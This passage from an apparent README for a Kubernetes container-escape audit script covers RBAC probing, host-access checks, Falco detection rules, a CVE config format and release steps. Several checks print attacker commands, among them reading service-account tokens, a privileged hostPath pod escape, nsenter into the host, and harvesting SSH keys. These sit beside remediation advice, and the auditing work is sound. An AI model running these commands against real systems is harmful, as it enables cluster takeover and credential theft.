```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/token
ls /run/secrets/
```

Remediation: Use projected service account tokens with short expiry:

```yaml
volumes:
  - name: token
    projected:
      sources:
        - serviceAccountToken:
            expirationSeconds: 3600
            path: token
```

#### Check 30 -- Kubernetes RBAC active probing (HIGH-CRITICAL)

The script actively POSTs read-only `SelfSubjectAccessReview` requests (each asks the API "am I allowed to…" and performs no action) covering the main escalation paths a stolen service-account token enables, grouped by class: **node-escape / workload creation** — `create pods` (kube-system *and* the pod's own namespace), `create`/`patch deployments`, `create` statefulsets / replicasets / daemonsets / jobs / cronjobs / replicationcontrollers (each runs a pod spec under that workload's SA; a privileged `hostPath` pod → root on a node, on *every* node for daemonsets); **RBAC self-grant** — `bind`/`create clusterrolebindings`, `create rolebindings`, and `escalate` on roles/clusterroles (the guardrail verb that bypasses "can't grant more than you hold"); **identity assumption** — `impersonate` users / **groups** (the `system:masters` group is instant cluster-admin) / serviceaccounts; **secret & credential harvesting** — `get`/`list secrets`, `get configmaps`; **lateral movement / node API** — `pods/exec`, `pods/attach`, `pods/portforward`, `pods/log`, and `nodes/proxy` (the kubelet API on every node). Severity is CRITICAL for the node-escape, self-grant, impersonation, secret-harvesting and kubelet paths, HIGH for the lateral-movement/info ones. **Important:** workload-creation paths equal node-root *only if admission control doesn't stop a privileged pod* — if Pod Security Admission is enforced at `restricted` (or Kyverno/Gatekeeper blocks privileged/hostPath/hostPID), `create pods` drops toward the workload's own SA rather than node root, so the finding is read alongside the admission-control posture. A read-only API pre-flight means the whole probe set is skipped cleanly when the API server isn't reachable from the pod.

```bash
# If create pods in kube-system is allowed
kubectl run escape --image=ubuntu --privileged --overrides='
{"spec":{"hostPID":true,"hostNetwork":true,
 "volumes":[{"name":"h","hostPath":{"path":"/"}}],
 "containers":[{"name":"c","image":"ubuntu",
   "volumeMounts":[{"name":"h","mountPath":"/host"}]}]}}'
```

Remediation: Full RBAC audit. Use namespace-scoped Roles rather than ClusterRoles.

</details>

<details>
<summary><h3>Host access</h3></summary>

#### Check 18 -- Namespace escape tooling (MEDIUM)

```bash
nsenter -t 1 -m -u -i -n -p -- bash
crictl ps && crictl exec -it <container-id> bash
```

Remediation: Minimal or distroless base images. Enforce image scanning in CI.

#### Check 21 -- SSH private keys readable (HIGH)

```bash
find / -name 'id_rsa' -o -name 'id_ed25519' -o -name '*.pem' 2>/dev/null
ssh -i /found/key user@internal-host
```

Remediation: Never bake SSH keys into images. Use short-lived certificates.

#### Check 31 -- Additional runtime sockets (CRITICAL)

```bash
# Podman
podman -r --url unix:///run/podman/podman.sock run --privileged ...

# BuildKit -- inject into CI builds or exfiltrate build secrets
buildctl --addr unix:///run/buildkit/buildkitd.sock build ...
```

Remediation: Audit all volume mounts for runtime socket paths.

</details>

## Integration

### Falco

This script is point-in-time. For continuous runtime detection, pair it with Falco rules covering:

- Writes to `release_agent` or `core_pattern`
- Spawning of `nsenter`, `unshare`, or `runc` inside containers
- Access to `/var/run/docker.sock`
- Unexpected outbound connections to `169.254.169.254`
- `AF_ALG` socket creation from non-root processes (Copy Fail indicator)
- `LD_PRELOAD` set to paths in `/tmp` or `/dev/shm` (NVIDIAScape indicator)
- Symlink creation over `/dev/null` or `/dev/pts/*` (runc CVE-2025-31133 indicator)
- `nft` execution or `nf_tables` interaction by non-root users (CVE-2026-23111 indicator)
- `pidfd_getfd` use against setuid processes by non-root users (CVE-2026-46333 indicator)
- `io_uring_setup` / `io_uring_enter` from unprivileged container processes (CVE-2026-43121 / io_uring LPE indicator)
- `setsockopt(TCP_ULP, "tls")` from workload processes (kTLS/sockmap UAF surface)
- Access to the kata-agent socket or writes into `/run/kata-containers/shared/*` (CVE-2026-41326 indicator)
- On arm64 KVM hosts: unexpected guest-driven activity around the vGIC-ITS / `/dev/kvm` (CVE-2026-46316 ITScape indicator)

### CI/CD

```bash
CRITICAL_COUNT=$(./container_escape_audit.sh --json --no-report \
  | jq '[.findings[] | select(.severity=="CRITICAL")] | length')
if [ "$CRITICAL_COUNT" -gt 0 ]; then
  echo "FAILED: $CRITICAL_COUNT critical escape vectors detected"
  exit 1
fi
```

### SIEM

```bash
./container_escape_audit.sh --json --no-report | \
  jq -c '.findings[]' | \
  while read -r finding; do
    curl -s -X POST https://your-siem/api/events \
      -H 'Content-Type: application/json' \
      -d "$finding"
  done
```

## CVE engine

CVE checks are driven by `cve_checks.conf` — a plain-text key=value database that lives alongside the script. The engine parses it at runtime and runs the appropriate test for each entry. The script does not need to be modified to add, update, or disable a CVE.

### Adding a new CVE

Append a block to `cve_checks.conf`:

```ini
cve_id=CVE-2025-XXXXX
name=Short name
cvss=8.1
severity=HIGH
check_type=compound
introduced=6.1
fixed_versions=6.6:6.6.50 6.12:6.12.5
upstream_ranges=introduced|6.1 range|6.1|6.6.50 range|6.7|6.12.5
distro_status=ubuntu|24.04|generic|fixed|6.8.0-50.50 debian|bookworm|fixed|6.1.120-1 debian|bullseye|vulnerable
vendor_defer=rhel|RHSA-2025-XXXX amazon|ALAS-CVE-2025-XXXXX
itw=no
poc_public=yes
cisa_kev=no
subsystem=fs/btrfs
module_names=btrfs
mitigation=none
socket_af=none
socket_type=none
socket_proto=none
what=What the vulnerability is...
impact=What an attacker can do...
exploit=How hard it is to exploit...
rec=How to fix it...
```

**Version fields (preferred, NVD-backed):**
- `upstream_ranges` — the authoritative source for **vanilla/mainline** kernels, taken from the NVD CPE configuration. Tokens are `introduced|<version>` (lower bound; below it ⇒ not-affected) and `range|<from-inclusive>|<fixed-exclusive>` (an affected interval). A vanilla kernel inside any range is vulnerable; outside all ranges it is not-affected (closed-world). Delimiter is `|` — never `:`, because Debian epochs use `:`. When NVD writes "Up to (**including**) X", encode the exclusive bound as the next patch release so X itself stays vulnerable.
- `distro_status` — per-distribution-release status for **packaged** kernels: `distro|release[|flavour]|status[|version]`, where status is `fixed` (with a package version), `not-affected`, or `vulnerable`. This is authoritative for distro kernels, whose back-ported fixes are invisible in the base version string. Ubuntu versions compare with the `ABI.upload` scheme; Debian with `dpkg` rules.
- `vendor_defer` — distributions (RHEL, Amazon, SUSE) whose back-port status can't be judged from a version string; the engine reports *defer to vendor advisory* rather than guessing.
- `fixed_versions` — the legacy flat field, still read as a fallback for entries not yet migrated.

To disable an entry without removing it, prefix its `cve_id` line with `#`.

**Every entry must include both `rec` and `mitigation`.** The `rec` field is the full remediation (usually "patch to version X"); the `mitigation` field is an interim compensating control that reduces risk before patching (for example a `modprobe` blacklist, a sysctl, or a seccomp rule). Both are surfaced together in each active finding's recommendation, so an operator always sees a fix *and* a stop-gap. If no interim control exists, set `mitigation=none` — the finding will then state "Interim mitigation: none available — patching/upgrading is the only remediation." A missing (rather than `none`) `mitigation` or `rec` field triggers an `[INFO]` warning at load time so the gap is visible. Inline `# comments` are stripped from machine-parsed fields (versions, enums, socket params, `arch`) but preserved verbatim in prose fields (`what`, `impact`, `exploit`, `rec`, `mitigation`, `notes`), so keep prose-field annotations inside the sentence rather than as trailing comments.

### Check types

| Type | What it does |
|------|-------------|
| `kernel_version` | Judges the running kernel against the entry's `upstream_ranges` / `distro_status` / `vendor_defer` (falling back to legacy `fixed_versions`) and returns a **vulnerable / not-affected / defer / unknown** verdict, using the detected distro, release, flavour and installed package version with the correct per-scheme comparator. Absent or unmatched data ⇒ *unknown*, never a silent pass. |
| `module_loaded` | Checks `/proc/modules` for the listed `module_names` |
| `socket_family` | Attempts to open a socket with the given `socket_af` / `socket_type` / `socket_proto` |
| `compound` | Runs the version verdict plus module and socket checks and synthesises a combined severity across four states: module currently loaded ⇒ CRITICAL regardless of blacklist; socket reachable with no effective module gate (no module test configured, or the module isn't blacklisted) ⇒ CRITICAL; socket reachable but the module is *confirmed* blacklisted ⇒ HIGH, not CRITICAL — the socket check only proves the socket family is reachable (e.g. AF_ALG core), not that the specific blacklisted transform can load, so a real blacklist is recognised as a genuine (if not bind()-level-verified) mitigation rather than discarded; otherwise HIGH/MEDIUM as before. A *defer*/*unknown* version verdict yields a "verify" finding rather than a clean pass. |
| `manual` | Advisory/tracking entry for runtime or userspace CVEs that do not reduce to a kernel test. Emits a finding at the configured `severity` for inventory; live detection is handled by a dedicated script check named in the entry's `rec`/`notes`. Optional `component` / `component_affected` / `component_fixed` keys document the affected package version. A `manual` entry may also carry version fields (e.g. cgroup CVE-2022-0492), which the engine surfaces as a **supporting** signal alongside the behavioural verdict. For `component=runc` entries specifically (CVE-2019-5736, CVE-2024-21626), the dispatch first checks whether check 52 already established a live runc version elsewhere in the run and, if so, renders a **definitive** verdict instead of the static advisory. |

### Architecture-specific CVEs

Some CVEs only affect one CPU architecture — for example **ITScape (CVE-2026-46316)** is arm64-only, and **Januscape (CVE-2026-53359)** is x86_64-only (it lives in KVM's Intel/AMD shadow-MMU code path, which arm64 KVM doesn't share). Add an `arch=` key to gate the entry:

```ini
arch=arm64    # or x86_64, etc.  Aliases (aarch64/arm64, amd64/x86_64) are normalised.
```

When `arch=` is present and does not match `uname -m`, the engine reports the CVE as **N/A (INFO)** on that host instead of running the version/module/socket test — preventing a false positive on kernel version alone. Entries without an `arch=` key (or with `arch=any`) are tested on every architecture, as before. The companion script check 51 performs a complementary architecture-aware probe that further distinguishes an arm64 KVM *host* from a *guest* vantage point.

### Container OS / distribution support

The version-verdict engine detects the running distribution from `/etc/os-release`'s `ID=` field and normalizes it against the vendor tokens used in `distro_status` / `vendor_defer`. Coverage as of v4.7.2:

| `/etc/os-release` `ID=` | Resolves to | Notes |
|---|---|---|
| `ubuntu` | `ubuntu` | Direct match; `ABI.upload` version comparator |
| `debian` | `debian` | Direct match; release resolved via `VERSION_CODENAME` (bookworm/bullseye/trixie), `dpkg`-correct comparator |
| `rhel` | `rhel` | Direct match |
| `fedora` | `fedora` | Direct match (also covers Fedora CoreOS, which reports `ID=fedora`) |
| `almalinux` | `almalinux` | Direct match |
| `amzn` | `amazon` | Normalized — Amazon Linux 2 and 2023 both report `ID=amzn`, not `amazon`, which previously made every `amazon\|...` row silently unreachable |
| `sles`, `sled`, `opensuse-leap`, `opensuse-tumbleweed` | `suse` | Normalized |
| `ol` | `oracle` | Normalized (no `oracle\|...` conf rows exist yet; ready when added) |
| `rhcos` (OpenShift nodes) | `openshift`, aliased to `rhel` | Dual-matched: an `openshift\|...` row is checked first, falling back to a plain `rhel\|...` row, since RHCOS is genuinely RHEL-based (`ID_LIKE="rhel fedora"`, confirmed against Red Hat's own documentation) but also carries OpenShift-specific advisories in the conf. **Caveat:** `distro_status` rows that key on release number are not reliably matched for RHCOS, since its `VERSION_ID` is the OpenShift version (e.g. `4.18`), not a RHEL release number — mapping OCP versions to underlying RHEL majors isn't derivable from `/etc/os-release` alone. `vendor_defer` rows (id-only, no release check) are unaffected by this and match correctly. |
| `azurelinux` (AKS nodes, Azure Linux 3.0+), `mariner` (legacy CBL-Mariner 1.0/2.0) | `azurelinux` | Both normalize to one token. Confirmed directly against a real `/etc/os-release` (via a systemd/mkosi bug report): Azure Linux 3.0+ reports `ID=azurelinux`; older CBL-Mariner releases reported `ID=mariner`. RPM-based (`tdnf`), Fedora-derived from v4.0 onward, with a general-purpose shell — unlike Bottlerocket/Talos below, the `rmmod`/`modprobe.d` mitigation commands in this conf should work on it. No `distro_status`/`vendor_defer` rows reference `azurelinux` yet, so version checks fall through to the heuristic upstream-version fallback described below until distro-specific data is added. |

**Known gaps — flagged rather than silently assumed to work:**
- **Alpine** — kernel-version comparison should function (it only reads `uname -r`), but this hasn't been verified end-to-end against a real Alpine host, and any recommendation text assuming `apt`/`yum`/`dnf` package managers won't apply (Alpine uses `apk`).
- **Bottlerocket, Talos** — intentionally immutable, container-only host OSes with no general-purpose shell or package manager by design. The `rmmod` / `/etc/modprobe.d` mitigation commands this tool recommends **do not apply** on these hosts — they need an image-level or admin-container remediation path that this version does not generate. Treat any finding on these platforms as "patch the kernel," not "apply the interim mitigation."
- **Flatcar, Photon OS, Rocky Linux, CentOS Stream** — no `distro_status`/`vendor_defer` rows reference these distributions yet in `cve_checks.conf`, and their `ID=` values have not been individually verified against the normalization map (Rocky/CentOS report `ID=rocky`/`ID=centos` and should pass through unnormalized/unmatched rather than mis-map to another distro, but this hasn't been tested on a real host). Distro-kernel version checks on these fall through to the heuristic fallback below rather than a distro-specific verdict.

**Heuristic fallback for unmatched distro kernels.** When a distro-packaged kernel has no matching `distro_status`/`vendor_defer` row — whether because the distro genuinely isn't covered yet, or a specific release is missing (this is how the missing `ubuntu|24.04|...` row for Copy Fail, CVE-2026-31431, was found) — the engine no longer returns a bare `unknown` with zero supporting signal. It compares the running kernel's base version (e.g. `6.17.0`, stripped of the distro suffix) against the CVE's NVD `upstream_ranges` and, depending on how far past the fix it is, does one of two things:

- **Same mainline series as the fix** (e.g. running `6.16.50` when the fix landed at `6.16.1`): surfaced as clearly-labeled, non-authoritative context only, never promoted to a verdict. Distro point-release numbering doesn't track upstream stable's 1:1 within a series, so this genuinely is just a heuristic that can be wrong in either direction.
- **A full mainline series past the fix** (e.g. running `6.17.x` when the fix landed in the `6.16` series): promoted to a confident `not-affected` verdict, not just an annotated `unknown`. kernel.org mainline releases are strictly cumulative — a distro's `6.17`-based kernel is necessarily built on top of everything already in `6.16`, since packagers build from an upstream tag and layer patches on top rather than forking away from upstream history. This is categorically different from same-series proximity and is safe to treat as a real answer rather than a guess.

A follow-up audit across all kernel-testable CVEs after adding this also found three long-standing entries — **DirtyCOW (CVE-2016-5195)**, **Flipping Pages (CVE-2024-1086)**, and **OverlayFS SetUID Copy-Up (CVE-2023-0386)** — whose `vendor_defer` fields pointed Ubuntu/Debian at a `see-distro_status` placeholder that didn't actually exist in those entries. Because `vendor_defer` is checked *before* this heuristic fallback, that dead-end silently prevented the promotion logic above from ever running for those three CVEs on Ubuntu/Debian, regardless of how far past the (very old) fix the kernel actually was. The dangling tokens have been removed so those hosts now correctly fall through to the heuristic/promotion path.

### Keeping the database current

Version `cve_checks.conf` separately from the script. When a distribution ships a patch for a listed CVE, add the version to `fixed_versions` for that entry. When in-the-wild status changes, update `itw=`. A suggested workflow:

```bash
# Pull the latest database from the repo
curl -sO https://raw.githubusercontent.com/liamromanis101/K8s-container_escape_audit/main/cve_checks.conf
```

## Releasing (maintainers)

Releases are cut as Git tags matching `v*`, which triggers the SLSA provenance workflow. The workflow hashes both release artifacts, generates a signed `multiple.intoto.jsonl` attestation, and attaches it to the GitHub release.

**Before tagging**, update the two small files `--check-updates` reads (both live at the repo root):

```bash
# release.txt: bare script version, matching SCRIPT_VERSION in container_escape_audit.sh
echo "4.7" > release.txt

# cve_release.txt: bare date, matching the "# Last updated:" trailer in cve_checks.conf
echo "2026-07-20" > cve_release.txt

git add release.txt cve_release.txt
git commit -m "Bump release.txt and cve_release.txt for vX.Y"
```

If either file is forgotten, `--check-updates` will under- or over-report what's available — e.g. `release.txt` left at the old version makes every subsequent run report `[Script]: No` even after a real release ships. There's no automated check for this drift yet; treat it as a manual step alongside bumping `SCRIPT_VERSION` in the script itself.

```bash
# Cut a new release from main (creates the tag, the release, and fires provenance)
gh release create vX.Y --target main --generate-notes

# Watch the provenance workflow
gh run watch

# Confirm the signed provenance attached to the release
gh api repos/liamromanis101/K8s-container_escape_audit/releases/tags/vX.Y \
  --jq '.assets[].name'   # expect: multiple.intoto.jsonl
```

Two points worth remembering: the provenance generator is **tag-triggered**, so the workflow runs on the tag push (not on a plain "release created" event); and a Git tag freezes the workflow file as it existed at that commit, so always land workflow fixes on `main` before cutting the tag.

## Contributing

When adding a new check function:

1. Add a `check_<name>()` function to the script
2. Call `add_finding` with all seven fields: id, severity, title, what, impact, exploitability, recommendation
3. Register the function call in the relevant MAIN section
4. Update the checks table in this README

To add or update a CVE, edit `cve_checks.conf` only — no script changes needed.

## Legal

For authorised security testing only. Running this against systems without explicit written permission from the system owner may be illegal in your jurisdiction. No liability is accepted for misuse.

Copyright (c) 2026 Liam Romanis. Licensed under [CC BY-NC 4.0](https://creativecommons.org/licenses/by-nc/4.0/) — free for non-commercial use with attribution. See [LICENSE](LICENSE) for full terms.

## References

- [Linux Capabilities man page](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [GTFOBins](https://gtfobins.github.io/)
- [Kubernetes Pod Security Admission](https://kubernetes.io/docs/concepts/security/pod-security-admission/)
- [CIS Kubernetes Benchmark](https://www.cisecurity.org/benchmark/kubernetes)
- [SLSA — Supply-chain Levels for Software Artifacts](https://slsa.dev/)
- [slsa-verifier](https://github.com/slsa-framework/slsa-verifier)
- [CVE-2026-31431 Copy Fail](https://en.wikipedia.org/wiki/Copy_Fail)
- [CVE-2026-46333 Ptrace credential hijack (Qualys TRU)](https://blog.qualys.com/vulnerabilities-threat-research/2026/05/20/cve-2026-46333-local-root-privilege-escalation-and-credential-disclosure-in-the-linux-kernel-ptrace-path)
- [CVE-2026-23111 nf_tables UAF](https://securityarsenal.com/blog/cve-2026-23111-linux-kernel-nftables-privilege-escalation-detection-and-hardening)
- [CVE-2026-46300 Fragnesia](https://ubuntu.com/blog/fragnesia-linux-vulnerability-fixes-available)
- [CVE-2026-43284 / CVE-2026-43500 Dirty Frag](https://www.openwall.com/lists/oss-security/2026/05/)
- [CVE-2026-43503 DirtyClone (JFrog Security Research)](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [CVE-2026-46331 pedit COW (Debian DSA-6355-1)](https://security-tracker.debian.org/tracker/CVE-2026-46331)
- [CVE-2024-1086 Flipping Pages](https://github.com/Notselwyn/CVE-2024-1086)
- [CVE-2025-23266 NVIDIAScape](https://www.wiz.io/blog/nvidia-ai-vulnerability-cve-2025-23266-nvidiascape)
- [CVE-2025-31133 runc masked path](https://www.cncf.io/blog/2025/11/28/runc-container-breakout-vulnerabilities-a-technical-overview/)
- [CVE-2026-34040 Docker Engine AuthZ plugin bypass (Cyera Research)](https://www.cyera.com/blog/cyera-research-discovers-docker-authorization-bypass-that-silently-disables-security-policies)
- [CVE-2026-46316 ITScape — KVM/arm64 guest-to-host escape](https://seclists.org/oss-sec/2026/q2/877)
- [CVE-2026-43121 io_uring zcrx freelist OOB](https://seclists.org/oss-sec/2026/q2/444)
- [CVE-2022-47939 ksmbd UAF RCE (Wiz)](https://www.wiz.io/blog/cve-2022-47939-critical-vulnerability-linux-kernel-ksmbd-module-everything-you-ne)
- [CVE-2026-41326 Kata CopyFile symlink subversion](https://github.com/kata-containers/kata-containers/security/advisories/GHSA-q49m-57vm-c8cc)
- [CVE-2026-46680 containerd runAsNonRoot bypass](https://github.com/containerd/containerd/security/advisories/GHSA-fqw6-gf59-qr4w)
- [CVE-2026-41579 runc /dev symlink](https://github.com/opencontainers/runc/security/advisories/GHSA-xjvp-4fhw-gc47)
- [CVE-2022-0847 DirtyPipe](https://dirtypipe.cm4all.com/)
- [CVE-2019-5736 runc escape](https://blog.dragonsector.pl/2019/02/cve-2019-5736-escape-from-docker-and.html)
- [CVE-2024-21626 Leaky Vessels (Snyk Labs)](https://labs.snyk.io/resources/cve-2024-21626-runc-process-cwd-container-breakout/)
- [Felix Wilhelm's cgroup release_agent PoC](https://twitter.com/_fel1x/status/1151487051986087936)
- [deepce](https://github.com/stealthcopter/deepce)
- [CDK](https://github.com/cdk-team/CDK)
- [Trail of Bits — Understanding and Hardening Linux Containers](https://github.com/trailofbits/publications/blob/master/papers/understanding_hardening_linux_containers.pdf)
- [CVE-2026-43494 PinTheft (V12 Security PoC)](https://github.com/v12-security/pocs/tree/main/pintheft)
